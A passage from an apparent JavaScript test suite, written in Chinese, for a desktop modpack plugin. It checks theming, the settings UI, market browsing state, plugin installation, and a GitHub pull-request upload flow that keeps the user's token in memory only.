  fs.writeFileSync(path.join(profile, '.dsh-market', 'state.json'), JSON.stringify({ groups: {}, groupOrder: [] }), 'utf8')
  const first = applyMarketGroups(profile, { 日常: ['dsh-context'] }, { packKey: 'pack-a' })
  assert(first.changed === true, '第一次要写进去')
  const second = applyMarketGroups(profile, { 日常: ['dsh-ops'] }, { packKey: 'pack-b' })
  assert(second.changed === true, '第二个包也要写进去')
  assert(Boolean(second.renames && second.renames['日常']), '撞名要报出改名')
  const state = JSON.parse(fs.readFileSync(path.join(profile, '.dsh-market', 'state.json'), 'utf8'))
  assert(Array.isArray(state.groups['日常']) && state.groups['日常'].includes('dsh-context'), '原来的组不能被动')
  assert(Array.isArray(state.groups['日常 2']) && state.groups['日常 2'].includes('dsh-ops'), '撞名的要落到「日常 2」')
  assert(state.groupOrigins['日常'] === 'pack-a' && state.groupOrigins['日常 2'] === 'pack-b', '来源要分开记')
  const again = applyMarketGroups(profile, { 日常: ['dsh-whale-widget'] }, { packKey: 'pack-a' })
  assert(again.changed === true, '同一个包再装要能并进原组')
  const after = JSON.parse(fs.readFileSync(path.join(profile, '.dsh-market', 'state.json'), 'utf8'))
  assert(after.groups['日常'].includes('dsh-whale-widget'), '同源并回「日常」')
  assert(after.groups['日常 3'] === undefined, '不该再建新组')
})

test('下载量按安装文件本身算，语言切换相关代码已全部移除', () => {
  const catalog = fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8')
  assert(/downloads: Number\.isFinite\(Number\(pack\.downloads\)\)/u.test(catalog), '下载量只认条目自己的字段，没有就存 null')
  const store = fs.readFileSync(new URL('../lib/store.mjs', import.meta.url), 'utf8')
  assert(!store.includes('uiLocale'), '配置里不该再有 uiLocale')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const gone of ['localeStore', 'setLocale', 'useLocale', 'uiLocale', 'Interface language']) {
    assert(!cli.includes(gone), '语言切换要彻底去掉，不能再留：' + gone)
  }
  assert(/const descOf = \(pack\) => \{/u.test(cli), '说明取中文优先')
  assert(cli.includes('下载量未统计'), '没有计数渠道就显示未统计，不能假装 0')
})
test('体量词条与水槽：按插件总数自动分档，类型太杂归到水槽，语言切换立刻生效', () => {
  const catalog = fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8')
  assert(/export function tierOf/u.test(catalog), '体量档位要有纯函数')
  assert(/\{ id: 'small', min: 0, max: 3 \}/u.test(catalog), '0-3 轻量')
  assert(/\{ id: 'medium', min: 4, max: 8 \}/u.test(catalog), '4-8 中型')
  assert(/\{ id: 'large', min: 9, max: 12 \}/u.test(catalog), '9-12 大型')
  assert(/id: 'huge', min: 13/u.test(catalog), '13+ 大宗')
  assert(catalog.includes("{ id: 'sink', label: '水槽' }"), '分类里要有水槽')
  const builder = fs.readFileSync(new URL('../../_market/modpack-catalog/scripts/build.mjs', import.meta.url), 'utf8')
  assert(/function tierOf\(count\)/u.test(builder), '构建脚本也要算档位')
  assert(builder.includes("pack.category = '水槽'"), '三种以上场景就归到水槽')
  assert(/kinds.size >= 3/u.test(builder), '水槽判定看插件分类种类数')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  for (const piece of ['const tierInfo', 'const tierTag', 'TIER_LABELS', '轻量', '大宗']) {
    assert(cli.includes(piece), '缺少：' + piece)
  }
  // 语言按钮高亮跟当前语言走：切页回来不能停在中文
})

test('配色：四套预设（默认墨绿）+ 自定义两个颜色，看不懂的颜色退回默认而不是把界面弄花', () => {
  assert(THEME_PRESETS.length === 4, '预设应该是四套（雾蓝保留，只是不再推荐）')
  assertEqual(themeOptions().map((item) => item.id), ['forest', 'mist', 'dusk', 'native'], '预设顺序照界面来')
  assert(themeOptions().every((item) => item.recommended === undefined), '卡面上不再有「推荐」二字')
  assert(!isHexColor('red') && !isHexColor('#12345') && isHexColor('#1B7BE8'), '只认 #rrggbb')
  const byDefault = themeOf({})
  assertEqual([byDefault.id, byDefault.primary, byDefault.accent], ['forest', '#2E7D6B', '#E0A33E'], '默认是墨绿')
  assertEqual(themeOf({ themeId: 'mist' }).id, 'mist', '雾蓝自己还在，选它就还是雾蓝')
  assert(!fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8').includes('" · 推荐"'), '界面不渲染推荐标')
  const custom = themeOf({ themeId: 'custom', themePrimary: '#112233', themeAccent: '#445566' })
  assertEqual([custom.primary, custom.accent], ['#112233', '#445566'], '自定义色照配置走')
  const broken = themeOf({ themeId: 'custom', themePrimary: 'nope', themeAccent: '#445566' })
  assertEqual(broken.primary, '#2E7D6B', '坏掉的主色退回预设色，不把界面弄透明')
  const unknown = themeOf({ themeId: 'nonsense' })
  assertEqual(unknown.id, 'forest', '不认识的预设 id 退回默认')
  const native = themeVars(themeOf({ themeId: 'native' }))
  assertEqual(Object.keys(native), [], '跟 DSH 原生时一个变量都不注入')
  const vars = themeVars(byDefault)
  assert(vars['--mp-primary'] === '#2E7D6B' && vars['--mp-accent'] === '#E0A33E', '主色与附属色要落在变量上')
  assert(Object.keys(vars).length >= 10, '变量要成组给：主/附属/描边/悬停/正文/卡片/页底')
  assert(themeCss(byDefault).startsWith(':root{') && themeCss(themeOf({ themeId: 'native' })) === '', 'native 不产出 CSS')
  // 落库要 clamp：clampConfig 不认识的 id 与坏颜色都要清掉
  const clamped = clampConfig({ themeId: 'nonsense', themePrimary: '#zzzzzz', themeAccent: '#16C2C8' })
  assertEqual([clamped.themeId, clamped.themePrimary, clamped.themeAccent], ['forest', '', '#16C2C8'], '设置层要把不合法值洗干净')
  // 服务端必须把 theme 与 themePresets 带进 status
  const source = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(source.includes('themePresets: themeOptions()'), 'status 要带预设清单')
  assert(source.includes('themeVars(theme)'), 'status 要带算好的变量（经典界面时会换成空对象）')
})

test('设置页：章节能跳、配色能选、自定义两个颜色留了接口', () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(source.includes('const SETTINGS_NAV = [["theme", "配色"]'), '设置页要有一排能跳的章节')
  assert(source.includes('doc.getElementById("mp-set-" + id)'), '跳转要按 id 找锚点')
  const anchors = (source.match(/id: "mp-set-/gu) || []).length
  assert(anchors >= 8, '每个章节都要挂 id 才能跳，实际只有 ' + anchors + ' 个')
  assert(source.includes('套用自定义') && source.includes('恢复默认'), '自定义颜色要有套用与恢复')
  assert(/patch\(\{ themeId: ["']custom["'], themePrimary:/u.test(source), '套用自定义要真的把 themeId 切成 custom')
  assert(source.includes('dsh-modpack-theme'), '要有一个专门注入主题变量的 style 节点')
  assert(source.includes('clearThemeVars') || source.includes('node.remove()'), '跟宿主原生时要能把注入的样式删干净')
  // 界面风格：新版与经典都能切，经典要能整块跳过配色与章节跳转
  assert(source.includes('{ id: "classic", title: "经典（改版前）"'), '设置里要有切回改版前的入口')
  assert(source.includes('patch({ uiStyle: choice.id })'), '风格切换按钮要真的落库')
  // 每个切换卡用自己那套写死的 hex 画预览，不受当前配色影响
  assert(/border: on \? "1\.5px solid " \+ choice\.primary : /u.test(source), '界面风格卡要按各自配色画边框')
  assert(/border: on \? "1\.5px solid " \+ \(preset\.primary/u.test(source), '配色预设卡也要用各自预设色画边框')
  assert(source.includes('classicUiNow') && source.includes('classicUiNow ? null : themeBox'), '经典模式不该渲染配色块')
  assert(source.includes('classicUi'), 'Page 里要按 classic 跳过注入')
})

test('设置页真的能渲染出「界面风格」与「配色与外观」两块（不是只有源码里有）', () => {
  // 这一条专门防一类静默事故：return 的括号早闭合一格，JS 用逗号表达式照常跑，
  // --check 也不报错，但函数实际只返回了后半截——2026-12 就因此出现过「设置里没有 UI 设置」。
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const React = {
    createElement: (type, props, ...children) => ({ el: true, type, props: props || {}, children: children.flat(Infinity) }),
    useState: (init) => [typeof init === 'function' ? init() : init, () => {}],
    useEffect: () => {}, useLayoutEffect: () => {}, useCallback: (fn) => fn,
    useMemo: (fn) => fn(), useRef: (value) => ({ current: value }), Fragment: 'fragment',
  }
  let mod = null
  const win = { __ModuleLoader__: { load: ({ factory }) => { mod = factory((name) => {
    if (name === 'react') return React
    throw new Error('unexpected require: ' + name)
  }) } } }
  new Function('window', 'document', source)(win, { createElement: () => ({}), head: { appendChild() {} }, body: {} })
  assert(typeof mod.SettingsPanel === 'function', 'SettingsPanel 要导出（渲染自测与被别处复用）')
  const status = {
    ok: true, profile: 'desktop', uiStyle: 'new',
    theme: { id: 'mist', primary: '#1B7BE8', accent: '#16C2C8', vars: { '--mp-primary': '#1B7BE8' } },
    themePresets: [{ id: 'forest', label: '墨绿 + 琥珀', primary: '#2E7D6B', accent: '#E0A33E', swatch: ['#2E7D6B', '#E0A33E', '#F2F7F5'], note: '默认' }],
    config: { showInSettings: true, showInSidebar: true, testMode: false, themeId: 'mist', themePrimary: '', themeAccent: '', catalogPageSize: 20 },
    placements: { settings: true, sidebar: true, pluginsTab: false },
    subplugins: [], history: [], paths: {},
  }
  const root = mod.SettingsPanel({ status, onOpenTree: () => {} })
  assert(root && Array.isArray(root.children), '设置页要返回一个容器')
  assert(root.children.filter(Boolean).length >= 11, '设置页的区块不能少（现在只有 ' + root.children.length + ' 个，说明 return 的括号又早闭合了）')
  const seen = []
  const walk = (node, depth = 0) => {
    if (depth > 200 || node === null || node === undefined || typeof node === 'boolean') return
    if (typeof node === 'string' || typeof node === 'number') { seen.push(String(node)); return }
    if (Array.isArray(node)) { for (const child of node) walk(child, depth + 1); return }
    if (!node.el) return
    if (typeof node.type === 'function') { walk(node.type({ ...node.props, children: node.children }), depth + 1); return }
    for (const child of node.children) walk(child, depth + 1)
  }
  walk(root)
  const text = seen.join(' ')
  for (const word of ['界面风格', '配色与外观', '测试模式', '附属小插件', '显示位置', '最近记录']) {
    assert(text.includes(word), '设置页渲染里要有「' + word + '」')
  }
  assert(text.includes('新版') && text.includes('经典（改版前）'), '界面风格两种都要能选')
  // 经典模式：配色块整块不出现
  seen.length = 0
  walk(mod.SettingsPanel({ status: { ...status, uiStyle: 'classic' }, onOpenTree: () => {} }))
  const classicText = seen.join(' ')
  assert(!classicText.includes('套用自定义') && !classicText.includes('只改本插件自己的界面'), '经典模式下不该出现配色块')
  assert(classicText.includes('界面风格'), '经典模式下仍要能切回新版')
})

test('配色改完立刻生效，且整片界面都跟着主题走（不是只有一条线）', () => {
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 保存配色那条接口要顺手把「算好的变量」回给界面，界面据此就地重挂，不用等下一次 /status
  assert(server.includes('theme: { ...themeNow, vars: config.uiStyle === \'classic\' ? {} : themeVars(themeNow)'), '保存设置要回 theme + vars')
  assert(server.includes('themePresets: themeOptions(),\n      })'), '保存设置还要回预设清单')
  // 客户端：模块级 liveTheme + 设置页推进 + Page 订阅
  for (const mark of ['const liveTheme = { value: null, listeners: new Set() }', 'const setLiveTheme = (next) =>', 'if (data.theme) setLiveTheme(', 'liveTheme.listeners.add(fn)']) {
    assert(cli.includes(mark), '缺这一段就做不到「点完立刻变」：' + mark)
  }
  // 整片上色：页底渐变、标题带、圆角、卡片阴影都要有 token
  for (const token of ['--mp-page-grad', '--mp-header', '--mp-radius', '--mp-shadow']) {
    assert(cli.includes(token), '整片换色缺 token：' + token)
  }
  assert(/background: themed \? "var\(--mp-page-grad, linear-gradient/u.test(cli), '未嵌入时整页要铺主题底')
  assert(cli.includes('background: "var(--mp-header, var(--mp-primary))"'), '要有整条标题带')
  assert(cli.includes('const themed = props.themeOn === true'), 'Home 要接 themed 开关')
  // 没有漏网的裸色：这些宿主色必须都套在 --mp-* 兜底里，否则换了主题还是原来的灰
  // 映射表那一行（"--mp-line": "var(--dsw-alias-border-l2)"）是原生模式的唯一出口，不算裸色
  const bareCount = (raw, wrapped) => cli.split('\n')
    .filter((line) => !/^\s*"--mp-[a-z0-9-]+":/u.test(line))
    .join('\n')
    .split(raw).length - cli.split(wrapped).length
  assertEqual(bareCount('var(--dsw-alias-border-l2)', 'var(--mp-line, var(--dsw-alias-border-l2))'), 0, '描边色还有没套 token 的')
  assertEqual(bareCount('var(--dsw-alias-label-primary)', 'var(--mp-text, var(--dsw-alias-label-primary))'), 0, '正文色还有没套 token 的')
  assertEqual(bareCount('var(--dsw-alias-label-tertiary)', 'var(--mp-muted, var(--dsw-alias-label-tertiary))'), 0, '次要文字还有没套 token 的')
  // 主题层的 token 清单要够铺满整片（至少 20 个）
  const theme = fs.readFileSync(new URL('../lib/theme.mjs', import.meta.url), 'utf8')
  const tokens = (theme.match(/'--mp-[a-z-]+'/gu) || []).length
  assert(tokens >= 20, '主题变量太少（' + tokens + ' 个），铺不满整个界面')
})

test('运行中这份是不是旧的：磁盘上的文件比加载时刻新就提示重启', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const idx = fs.readFileSync(path.join(root, 'index.js'), 'utf8')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  for (const mark of ['const LOADED_AT = Date.now()', 'function runtimeFreshness()', 'newestMtime: Math.round(newest)', 'stale: newest > LOADED_AT + 1500', 'runtime: (() => {']) {
    assert(idx.includes(mark), '服务端要能报「磁盘文件比运行中这份新」：' + mark)
  }
  assert(cli.includes('插件文件已更新'), '界面上要有「插件文件已更新」的提示')
  assert(cli.includes('完全退出 DSH 再打开'), '提示要说清楚怎么才算重启，而不是含糊的「重启一下」')
  assert(cli.includes('const rt = status && status.runtime'), '提示要读 status.runtime')
})

test('插件树右侧：版本要求 / 要求方 / 已装版本 / 树来源 / 是否安装 按这个顺序给', () => {
  const dir = tmpDir('graph-detail')
  const mods = path.join(dir, 'node_modules')
  const writePkg = (name, pkg) => {
    const target = path.join(mods, ...name.split('/'))
    fs.mkdirSync(target, { recursive: true })
    fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({ name, version: '1.0.0', ...pkg }))
  }
  writePkg('dsh-a', { version: '1.0.0', dependencies: { 'dsh-b': '^0.2.2-rc.2' } })
  writePkg('dsh-b', { version: '1.0.0' })
  const relations = buildRelations(path.resolve(new URL('..', import.meta.url).pathname.replace(/^\//u, '')), dir, { showModpackMarket: true }, ['dsh-a'])
  const dep = relations.nodes.find((node) => node.id === 'dep:dsh-b')
  assert(Boolean(dep), '依赖节点要画出来')
  assertEqual(Object.keys(dep.detail).slice(0, 5), ['版本要求', '要求方', '已装版本', '树来源', '是否安装'], '右侧顺序固定为：版本要求 → 要求方 → 已装版本 → 树来源 → 是否安装')
  assertEqual(Object.keys(dep.detail)[5], '说明', '说明放在这五行之后，别把关键信息挤下去')
  assertEqual(dep.detail['版本要求'], '^0.2.2-rc.2', '要求范围照声明原文')
  assertEqual(dep.detail['要求方'], 'dsh-a', '要写清是谁要的')
  assertEqual(dep.detail['是否安装'], '是（本机单独装了）', '装了就写是')
  assertEqual(dep.detail['树来源'], 'dsh-a → dsh-b', '树来源给一条能一眼读懂的链')
  const market = buildRelations(path.resolve(new URL('..', import.meta.url).pathname.replace(/^\//u, '')), dir, { showModpackMarket: true }, ['dsh-not-installed'])
  const root = market.nodes.find((node) => node.kind === 'plugin')
  assertEqual([root.detail['是否安装'], root.detail['已装版本']], ['否', '无'], '没装的插件写「否 / 无」，不要空着')
})

test('代码地图：每个模块都有一行去处，大文件有区块注释（省得下次满仓找）', () => {
  const map = fs.readFileSync(new URL('../docs/CODE-MAP.md', import.meta.url), 'utf8')
  const libs = fs.readdirSync(new URL('../lib/', import.meta.url)).filter((f) => f.endsWith('.mjs'))
  assert(map.includes('CODE-MAP'), '要有标题')
  assert(map.includes('功能 → 去哪找'), '要有「功能 → 去哪找」表')
  assert(map.includes('常见改动的连锁清单'), '要有连锁改动清单')
  for (const file of ['index.js', 'client.js', 'assets/install-stub.mjs']) assert(map.includes(file), '地图里缺 ' + file)
  for (const file of libs) assert(map.includes('lib/' + file), '地图里缺 lib/' + file)
  assert(libs.length >= 15, '库文件数量应不少于 15 个')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const sections = ['PackPanel', 'InstallPanel', 'MarketPanel', 'SettingsPanel', 'JobDock', 'Home']
  for (const name of sections) assert(cli.includes('// ===== [区块] ') && cli.includes('：' + name + ' ====='), '缺区块注释：' + name)
  assert(cli.includes('docs/CODE-MAP.md'), 'client.js 头部要指向代码地图')
  const idx = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(idx.includes('docs/CODE-MAP.md'), 'index.js 头部要指向代码地图')
  assert(idx.includes('readJsonBody(req)'), '路由体写法要写进文件头')
})
test('社区资源：连点五次标签会闪 1 秒那句自嘲，且改名后旧名字不再出现', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('不不不，我资源无疑是贫乏的'), '彩蛋文案要在')
  assert(cli.includes('eggClicks.current.length < 5'), '五次以内不该触发')
  assert(cli.includes('now - at < 1500'), '连点窗口是 1.5 秒')
  assert(cli.includes('setTimeout(() => { eggTimer.current = 0; setEggMsg("") }, 1000)'), '提示只留 1 秒')
  assert(cli.includes('if (key === "market") spotEgg()'), '点「社区资源」标签时计数')
  assert(cli.includes('const eggNode = eggMsg'), '提示条要渲染出来')
  assert(!cli.includes('"整合包市场"'), '旧名字不该再出现在界面文案里')
  assert(!cli.includes('显示「整合包市场」'), '设置里的开关文案也要改名')
})

test('社区资源：分类名助手要先定义再给分类下拉用（避免 TDZ 白屏）', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const cat = cli.indexOf('const catLabel = (name) =>')
  const chips = cli.indexOf('const chips = [{ id: "all"')
  assert(cat > 0 && chips > 0, '两个都要在')
  assert(cat < chips, 'catLabel 必须在 chips 之前定义，否则分类下拉一渲染就 ReferenceError')
})

test('两个插件市场界面的分类次序都跟插件市场自己声明的一致', () => {
  const cat = fs.readFileSync(new URL('../lib/market-catalog.mjs', import.meta.url), 'utf8')
  assert(!cat.includes('const order = new Map(CATEGORY_FALLBACK.map((item, i) => [item.id, i]))'), '分类不能用我们内置的表重排（那会跟市场那一列对不上）')
  assert(cat.includes('顺序就是市场目录 metadata.categories 的声明顺序'), '注释要写清楚顺序来源')
  assert(cat.includes('const compareMarket = (sort, categoryOrder) =>'), '默认排序要能拿到分类次序')
  assert(cat.includes('if (ca !== cb) return ca - cb'), '默认排序先按市场分类次序排')
  assert(cat.includes('const categoryOrder = new Map(index.categories.map((c, i) => [c.id, i]))'), '分类次序取自目录里的 categories')
})

test('社区资源：切到别的页再回来，大类、搜索框文字与列表都还是上次的样子', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('const marketUi = { value: { kind: "modpack", pack: null, plugin: null } }'), '要有模块级的社区资源状态')
  assert(/function saveMarketUi\(slice, next\)/u.test(cli), '要能按层存快照')
  assert(cli.includes('function saveMarketKind('), '大类也要记住')
  assert(cli.includes('const pluginSnap = readMarketUi().plugin || {}'), '插件层挂载时读快照')
  assert(cli.includes('const [query, setQuery] = useState(typeof pluginSnap.query === "string" ? pluginSnap.query : "")'), '搜索框里的字要恢复')
  assert(cli.includes('const packSnap = readMarketUi().pack || {}'), '整合包层挂载时读快照')
  assert(cli.includes('saveMarketUi("plugin", { query, category, sort, items, total, page, hasMore, chips, view, detail })'), '插件层变化要写回（含打开着的详情）')
  assert(cli.includes('saveMarketUi("pack", { view, summary, items, total, page, hasMore, query, category, sort, detail, dataReady: true })'), '整合包层变化要写回')
  assert(cli.includes('const restoredPack = useRef(packSnap.dataReady === true)'), '恢复过就别再首屏重拉')
  assert(cli.includes('const skipFirstSearch = useRef(packSnap.dataReady === true)'), '恢复过就别用同一组条件再查一遍')
  assert(cli.includes('exports.__marketUi = marketUi'), '给自测留个入口')
})

test('社区资源的「插件」这一层能直接装：同一来源 name@version，优先宿主管理器', () => {
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(server.includes("route('/dsh-modpack-kit/api/plugin/install'"), '要有装插件的路由')
  assert(server.includes("const wanted = /^[0-9]+\\.[0-9]+\\.[0-9]+(?:-[0-9A-Za-z.-]+)?$/u.test(version) ? name + '@' + version : name"), '带版本就按 name@version，跟插件市场同一来源')
  assert(server.includes('manager.installBundle(wanted, { enabled: true })'), '优先宿主插件管理器')
  assert(server.includes("runDshPlugin(profile, ['add', wanted]"), '管理器不在时退回官方命令行')
  assert(server.includes("json(res, 400, { ok: false, error: '插件名不合法' })"), '插件名要校验')
  assert(cli.includes('const installOne = async (item) =>'), '列表每行要能装')
  assert(cli.includes('withAgentConfirm((extra) => api("/plugin/install", { name: item.name, version: item.version || "", ...extra }), "安装这个插件")'), '走新路由并带 agent 确认')
  assert(cli.includes('if (!item.installed) return "下载并安装"'), '没装时按钮叫「下载并安装」，比「安装」更明确')
  assert(cli.includes('if (item.updateAvailable) return "更新到 " + item.version'), '有新版就叫更新')
  assert(cli.includes('（重启 DSH 后生效）'), '重启提示')
  assert(cli.includes('装完市场认成市场版'), '说明来源与市场一致')
  assert(!cli.includes('不重复实现一套安装'), '旧的「不在这里装」的说法要撤掉')
  assert(cli.includes('onClick: () => openDetail(item)'), '点行要像整合包一样展开详情')
  assert(cli.includes('const versionLine = (item) =>'), '详情页要写清本机与市场两侧的版本关系')
  assert(cli.includes('已是当前最新版（v" + item.version + "）'), '版本相同要说「已是当前最新版」')
  assert(cli.includes('"查看 ›"'), '行右侧给一个「查看」提示，而不是直接放按钮')
  assert(cli.includes('点「返回列表」回到刚才那页，搜索与分类都还在。'), '详情页要能回列表')
})

test('社区资源详情：插件介绍取自插件市场目录，且能整块收起；底下两句是干脆话', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('const pluginDescCache = new Map()'), '插件介绍要按名字缓存')
  assert(cli.includes('function cachedPluginDesc(name)'), '要能读缓存')
  assert(cli.includes('api("/catalog/lookup", { names: missing.slice(0, 200) })'), '包里没写说明时去问插件市场目录')
  assert(cli.includes('const pluginDescOf = (plugin) =>'), '介绍要有一个统一取值函数')
  assert(cli.includes('插件市场里没有它的介绍。'), '市场也没有时给一句实话，而不是甩锅给作者')
  assert(!cli.includes('作者没写这个插件的说明'), '不该再拿「作者没写说明」当默认文案')
  assert(cli.includes('onClick: () => setDescOpen(!descOpen)'), '介绍要能折叠')
  assert(cli.includes('descOpen ? "收起介绍" : "显示介绍"'), '折叠按钮文案')
  assert(cli.includes('descOpen ? h("span", { style: hint }, pluginDescOf(plugin)) : null'), '收起时只留插件名与版本')
  assert(cli.includes('安装时按上面的版本从插件市场取包；取不到就明确报错，不会拿别的东西顶替。'), '底下第一句改成明确口径')
  assert(cli.includes('这里只数清单里的顶层插件；像壁纸引擎那样由插件自己带的一组组件不算在里面，装好后由那个插件自己管理。'), '底下第二句改成明确口径')
})

test('一键上传：用自己的 GitHub 凭据开 PR，凭据不进设置、不进整合包', () => {
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const github = fs.readFileSync(new URL('../lib/github.mjs', import.meta.url), 'utf8')
  assert(server.includes("communityRoute('/dsh-modpack-kit/api/upload/status'"), '要有上传状态接口')
  assert(server.includes("communityRoute('/dsh-modpack-kit/api/upload/token'"), '要有保存凭据接口')
  assert(server.includes("communityRoute('/dsh-modpack-kit/api/upload/submit'"), '要有提交接口')
  // 凭据只在内存：不落盘、每次重填、用后立刻清除
  assert(!server.includes('upload-token.json'), '凭据不许再写文件')
  assert(!server.includes('0o600'), '不该再有写凭据文件的权限设置')
  assert(server.includes('memoryOnly: true'), '状态里要如实说是内存态')
  assert(server.includes('const clearUploadToken = () =>'), '要有一键清掉内存凭据的函数')
  assert(server.includes('const setUploadToken = (token) =>'), '凭据只通过内存设置')
  assert(!/config\.githubToken|settings\.githubToken/u.test(server), '凭据不许进设置（否则会被打进整合包）')
  assert(server.includes("uploadWho = { token: '', login: '' }") || server.includes('let uploadWho'), '登录名在内存里缓存')
  assert(server.includes("UPLOAD_REPO = 'Vesna-Strivozha-cn/dsh-modpack-catalog'"), '默认提到自建目录仓库')
  assert(server.includes("if (!/^[A-Za-z0-9_]{20,}$/u.test(token))"), 'token 形状先校验')
  assert(server.includes('whoAmI(token)'), '存之前先问一次「我是谁」，免得存错的')
  assert(server.includes("const slug = String(fileName).replace(/\\.dshpack$/iu, '')"), 'id 从文件名来')
  assert(server.includes("customization: strategy === 'lite' ? 'none' : 'custom'"), '按包格式推出「无修改 / 有自定义」')
  assert(server.includes('UPLOAD_MAX_BYTES'), '提交大小要有上限')
  assert(github.includes('export async function whoAmI(token)'), 'github.mjs 要能验证账号')
  assert(github.includes('export async function ensureFork('), '没 fork 要自动建')
  assert(github.includes('export async function openPackPullRequest('), '要能开 PR')
  assert(github.includes('--ssl-no-revoke'), 'curl 走本机代理要跳过吊销检查')
  assert(github.includes('export function entryFileName('), '条目文件名集中管理')
  assert(github.includes('export function packFileName('), '包文件名集中管理')
  assert(github.includes("return id + '-' + strategy + '.dshpack'"), 'packFileName 只给裸文件名（条目 file 不能带 packs/ 前缀）')
  assert(cli.includes('function UploadPanel(props)'), '要有上传面板')
  assert(cli.includes('api("/upload/status")'), '先读配置状态')
  assert(cli.includes('api("/upload/token", { token: token.trim() })'), '保存/清除凭据走这条')
  assert(cli.includes('api("/upload/submit", {'), '提交走这条')
  assert(cli.includes('bytesToBase64(buffer)'), '文件要转成 base64 再发')
  assert(cli.includes('只收轻量包（无修改）和混合包（有自定义）'), '说明收什么包')
  assert(cli.includes('"上传我的整合包"'), '列表头部要有入口')
  assert(cli.includes('setView("upload")'), '点入口切到上传页')
  assert(cli.includes('if (view === "upload")'), '上传页要单独渲染')
  assert(cli.includes('凭据只在内存里'), '跟用户讲清凭据只在内存里')
  // 上传走任务队列：进度在悬浮窗，失败停在那一行等「我已知晓」
  assert(server.includes("createJob('upload'"), '上传要变成任务')
  assert(server.includes('async: true, job: publicJob(job)'), '提交立即返回任务，不等结果')
  assert(server.includes('clearUploadToken()'), '任务结束时清掉内存里的凭据')
  assert(cli.includes('进度显示在左下角悬浮窗'), '界面上要说进度在悬浮窗')
  assert(cli.includes('"我已知晓"'), '失败的任务给「我已知晓」')
  assert(cli.includes('"打开 PR #"'), '完成的任务给「打开 PR」')
  assert(cli.includes('upload: "上传"'), '进度窗要认出上传任务')
  // 真实下载量：包可以放进使用者自己的 Release，目录读 download_count
  assert(server.includes("const host = body.host === 'release' ? 'release' : 'repo'"), '上传要能选存放方式')
  assert(server.includes('ensureRelease(token, releaseRepo, releaseTag'), '放进 Release 要先确保它有')
  assert(server.includes('uploadReleaseAsset(token, releaseRepo, release.id, file, bytes'), '把包当资产传上去')
  assert(server.includes("host === 'release' ? '' : 'packs/' + file"), '放 Release 时 PR 里只带条目')
  assert(github.includes('export async function ensureRelease('), 'github.mjs 要能建 Release')
  assert(github.includes('export async function uploadReleaseAsset('), 'github.mjs 要能传资产')
  assert(github.includes('uploads.github.com'), '资产上传走 uploads.github.com')
  assert(fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8').includes('downloads:'), '目录里登记的下载数要读进来（Release 托管时由构建脚本写真实 download_count）')
  assert(cli.includes('放进我的 Release（真实下载量）'), '界面要给出这条途径并说明好处')
  assert(cli.includes('host === "release" ? { repo: repoInput.trim(), tag: tagInput.trim() }'), '选了 Release 才传仓库与 tag')
  // 上传前先看一眼清单、顺手改词条（2026-11-29）
  assert(server.includes("communityRoute('/dsh-modpack-kit/api/upload/preview'"), '要能只读清单做预览')
  assert(server.includes('const edits = body.edits'), '提交要收用户改过的词条')
  assert(server.includes('rewritePackManifest(bytes, edits)'), '改词条要写回包内清单')
  assert(fs.readFileSync(new URL('../lib/repack.mjs', import.meta.url), 'utf8').includes('export function rewritePackManifest('), 'repack.mjs 要能重写清单')
  assert(cli.includes('api("/upload/preview"'), '选完包先预览清单')
  assert(cli.includes('改一下词条'), '要能改名称/作者/简介')
  assert(cli.includes('浏览文件夹…'), '要能像安装页一样浏览文件夹')
  assert(cli.includes('确认上传（开 PR）'), '改完再确认上传')
  assert(cli.includes('会改：'), '改了要明确说会写回包里')
  assert(server.includes('pluginList,'), '预览要把插件清单也回给界面')
  assert(server.includes('configMode: withConfig.length > 0'), '要能算出「默认配置 / 有自定义配置」')
  assert(server.includes("const withData = pluginList.filter((item) => item.dataIncluded)"), '要能算出带数据的插件数')
  assert(cli.includes('这个包里大致有什么'), '选包后要给一块可折叠的概况')
  assert(cli.includes('const pluginRow = (item) =>'), '插件逐条列出来')
  assert(cli.includes('"自定义配置"') && cli.includes('"默认配置"'), '每条要标明是默认配置还是自定义')
  assert(cli.includes('"带数据"') && cli.includes('"本体在包里"'), '带数据与带本体要单独标')
  assert(cli.includes('const stepCard = (no, title, statusNode, body) =>'), '上传页按步骤分卡片')
  const catalogLib = fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8')
  assert(catalogLib.includes("pack.host === 'release'"), '读目录时要认 release 托管的条目')
  assert(catalogLib.includes('releases/download/'), '没有 downloadUrl 时按约定拼 Release 下载地址')

  // 上传这条链的漏洞修复（2026-11-29 整体排查）
  // 1) 读包时必须带上 config，否则 extraScanRules / blockHighRisk 那类配置不生效
  assert(server.includes('scanBeforeInstall: false'), '读包时把扫描挪到安装那步，先看清单')
  assert(!/inspectPackBuffer\(bytes, config\)/u.test(server), '不能把 config 当成 options 传进去')
